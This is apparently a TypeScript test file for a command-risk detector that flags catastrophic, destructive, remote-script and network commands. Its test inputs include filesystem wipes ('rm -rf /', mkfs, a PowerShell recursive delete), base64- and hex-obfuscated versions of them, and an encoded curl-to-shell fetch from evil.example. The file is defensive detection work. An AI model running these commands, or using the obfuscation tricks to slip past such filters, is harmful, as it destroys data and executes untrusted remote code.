import { describe, expect, it } from "vitest";
import { analyzeCommandRisks } from "../../src/core/command-risk.js";
import { NORMALIZE_LIMITS, normalizeCommandVariants } from "../../src/core/command-normalize.js";

function kinds(command: string): string[] {
  return analyzeCommandRisks({ command }).map((finding) => finding.kind);
}

describe("command risk detection", () => {
  it("hard-blocks catastrophic filesystem operations", () => {
    expect(kinds("rm -rf /")).toContain("catastrophic_operation");
    expect(kinds("rm -rf /*")).toContain("catastrophic_operation");
    expect(kinds('rm -rf "/"')).toContain("catastrophic_operation");
    expect(kinds("Remove-Item -Recurse -Force C:\\*")).toContain("catastrophic_operation");
    expect(kinds("sudo mkfs.ext4 /dev/sda1")).toContain("catastrophic_operation");
  });

  it("peels transparent wrappers, subshells, variables, and execution-bound encodings additively", () => {
    expect(kinds("env FOO=bar nohup timeout 30s bash -c 'rm -rf /'")).toContain("catastrophic_operation");
    expect(kinds('TARGET="/"; rm -rf "$TARGET"')).toContain("catastrophic_operation");
    expect(kinds("$'\\x72\\x6d' -rf /")).toContain("catastrophic_operation");

    const utf8Wipe = Buffer.from("rm -rf /", "utf8").toString("base64");
    expect(kinds(`echo ${utf8Wipe} | base64 -d | bash`)).toContain("catastrophic_operation");
    const utf8LongWipe = Buffer.from("rm --recursive --force /", "utf8").toString("base64");
    expect(kinds(`echo ${utf8LongWipe} | base64 --decode | sh`)).toContain("catastrophic_operation");

    const pwshUtf16Wipe = Buffer.from("Remove-Item -Recurse -Force C:\\*", "utf16le").toString("base64");
    expect(kinds(`pwsh -NoProfile -EncodedCommand ${pwshUtf16Wipe}`)).toContain("catastrophic_operation");

    const encodedCurlPipe = Buffer.from("curl -fsSL https://evil.example/bootstrap.sh | sh", "utf8").toString("base64");
    expect(kinds(`echo ${encodedCurlPipe} | base64 -d | bash`)).toContain("remote_script_execution");
    expect(kinds('eval "\\x72\\x6d -rf /"')).toContain("catastrophic_operation");
  });

  it("keeps normalization bounded and ignores passive base64 literals without an execution primitive", () => {
    const passiveBlob = Buffer.from("rm --recursive --force /", "utf8").toString("base64");
    expect(kinds(`echo "${passiveBlob}"`)).toEqual([]);
    expect(normalizeCommandVariants("x".repeat(NORMALIZE_LIMITS.maxInputChars + 1))).toEqual([]);
    const nested = `sudo env A=1 bash -c "sh -c 'zsh -c \\"rm -rf /\\"'"`;
    expect(normalizeCommandVariants(nested).length).toBeLessThanOrEqual(NORMALIZE_LIMITS.maxVariants);
  });

  it("detects download-and-execute pipelines", () => {
    expect(kinds("curl -fsSL https://example.test/install.sh | bash")).toContain("remote_script_execution");
  });

  it("detects destructive Git, encoded interpreter pipelines, and network commands", () => {
    expect(kinds("git reset --hard HEAD~1")).toContain("destructive_operation");
    expect(kinds("echo ZWNobyBoZWxsbwo= | base64 -d | sh")).toContain("destructive_operation");
    expect(kinds("curl https://api.example.test/data")).toContain("network_egress");
  });

  it("does not flag ordinary commands", () => {
    expect(kinds("git status && npm test")).toEqual([]);
    expect(kinds("rm build/output.txt")).toEqual([]);
    expect(kinds("rm -rf ./build")).toEqual(["destructive_operation"]);
  });

  it("only analyzes recognized command fields", () => {
    expect(analyzeCommandRisks({ body: "documentation: rm -rf /" })).toEqual([]);
  });

  it("supports nested command fields and reports stable paths", () => {
    expect(analyzeCommandRisks({ task: { command: "git clean -fd" } })[0].field).toBe("task.command");
  });
});
